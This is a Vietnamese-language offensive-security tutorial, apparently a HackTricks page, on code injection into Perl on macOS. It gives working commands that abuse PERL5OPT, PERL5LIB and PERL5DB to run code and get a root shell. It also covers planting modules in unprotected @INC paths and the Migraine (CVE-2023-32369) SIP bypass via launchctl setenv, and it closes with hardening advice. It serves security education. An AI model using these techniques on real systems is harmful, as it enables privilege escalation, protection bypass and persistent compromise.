# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Tiêm mã vào ứng dụng Perl trên macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Thông qua biến môi trường `PERL5OPT` & `PERL5LIB`

Dùng biến môi trường **`PERL5OPT`** , có thể khiến **Perl** thực thi các lệnh tùy ý khi trình thông dịch khởi động (thậm chí **trước** khi phân tích dòng đầu tiên của tập lệnh mục tiêu).  
Ví dụ, hãy tạo tập lệnh sau:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Bây giờ, hãy **xuất biến môi trường** và thực thi tập lệnh **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Một lựa chọn khác là tạo một mô-đun Perl (ví dụ: `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Sau đó dùng các biến môi trường để mô-đun được tìm thấy và tự động tải:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Các biến môi trường thú vị khác

- **`PERL5DB`** – khi trình thông dịch được khởi chạy với cờ **`-d`** (trình gỡ lỗi), nội dung của `PERL5DB` sẽ được thực thi dưới dạng mã Perl *bên trong* ngữ cảnh trình gỡ lỗi.  
  Nếu bạn có thể kiểm soát cả môi trường **lẫn** các cờ dòng lệnh của một tiến trình Perl có đặc quyền, bạn có thể làm như sau:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – trên Windows, biến này kiểm soát tệp thực thi shell mà Perl sẽ dùng khi cần khởi chạy shell. Biến này chỉ được đề cập ở đây cho đầy đủ, vì nó không liên quan đến macOS.

Mặc dù `PERL5DB` yêu cầu tùy chọn `-d`, nhưng thường có các tập lệnh bảo trì hoặc cài đặt được chạy với quyền *root* và bật cờ này để chẩn đoán chi tiết, khiến biến này trở thành một phương thức leo thang đặc quyền khả thi.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Thông qua các phần phụ thuộc (lạm dụng @INC)

Có thể liệt kê đường dẫn include mà Perl sẽ tìm kiếm (**`@INC`**) bằng cách chạy:

```bash
perl -e 'print join("\n", @INC)'
```

Kết quả điển hình trên macOS 13/14 trông như sau:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Một số thư mục được trả về thậm chí không tồn tại, nhưng **`/Library/Perl/5.30`** có tồn tại, *không* được SIP bảo vệ và nằm *trước* các thư mục được SIP bảo vệ. Do đó, nếu bạn có thể ghi với quyền *root* , bạn có thể thả một mô-đun độc hại (ví dụ: `File/Basename.pm`) để bất kỳ tập lệnh nào có đặc quyền nhập mô-đun đó đều *ưu tiên* tải mô-đun này.

> [!WARNING]
> Bạn vẫn cần quyền **root** để ghi bên trong `/Library/Perl`, và macOS sẽ hiển thị lời nhắc **TCC** yêu cầu *Quyền truy cập toàn bộ ổ đĩa* cho tiến trình thực hiện thao tác ghi.

Ví dụ, nếu một tập lệnh nhập **`use File::Basename;`** , thì có thể tạo `/Library/Perl/5.30/File/Basename.pm` chứa mã do kẻ tấn công kiểm soát.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Vượt qua SIP thông qua Trợ lý di chuyển (CVE-2023-32369 “Migraine”)

Vào tháng 5 năm 2023, Microsoft công bố **CVE-2023-32369**, có biệt danh là **Migraine**, một kỹ thuật hậu khai thác cho phép kẻ tấn công có quyền *root* **vượt qua hoàn toàn System Integrity Protection (SIP)**.  
Thành phần dễ bị tấn công là **`systemmigrationd`**, một daemon có quyền **`com.apple.rootless.install.heritable`**. Mọi tiến trình con do daemon này khởi chạy đều kế thừa quyền đó và do vậy chạy **bên ngoài** các hạn chế của SIP.<sup>[[1]](#references)</sup>

Trong số các tiến trình con mà các nhà nghiên cứu xác định có trình thông dịch do Apple ký:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Vì Perl tuân theo `PERL5OPT` (và Bash tuân theo `BASH_ENV`), chỉ cần đầu độc *môi trường* của daemon là đủ để thực thi mã tùy ý trong một ngữ cảnh không có SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Khi `migrateLocalKDC` chạy, `/usr/bin/perl` khởi động với `PERL5OPT` độc hại và thực thi `/private/tmp/migraine.sh` *trước khi SIP được bật lại*. Từ tập lệnh đó, chẳng hạn, bạn có thể sao chép một tải trọng vào bên trong **`/System/Library/LaunchDaemons`** hoặc gán thuộc tính mở rộng `com.apple.rootless` để khiến một tệp **không thể bị xóa**.

Apple đã khắc phục sự cố trong macOS **Ventura 13.4**, **Monterey 12.6.6** và **Big Sur 11.7.7**, nhưng các hệ thống cũ hơn hoặc chưa được vá vẫn có thể bị khai thác.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Khuyến nghị tăng cường bảo mật

1. **Xóa các biến nguy hiểm** – các launchdaemon hoặc công việc cron chạy với quyền đặc biệt nên khởi chạy trong môi trường sạch (`launchctl unsetenv PERL5OPT`, `env -i`, v.v.).
2. **Tránh chạy trình thông dịch với quyền root** trừ khi thật sự cần thiết. Hãy dùng các tệp nhị phân đã biên dịch hoặc hạ quyền sớm.
3. **Đóng gói tập lệnh cùng với `-T` (chế độ taint)** để Perl bỏ qua `PERL5OPT` và các tùy chọn không an toàn khác khi bật kiểm tra taint.
4. **Luôn cập nhật macOS** – “Migraine” đã được vá đầy đủ trong các phiên bản hiện tại.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Blog Bảo mật Microsoft – Lỗ hổng macOS mới, Migraine, có thể vượt qua System Integrity Protection (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Phần 1 - Vượt qua SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
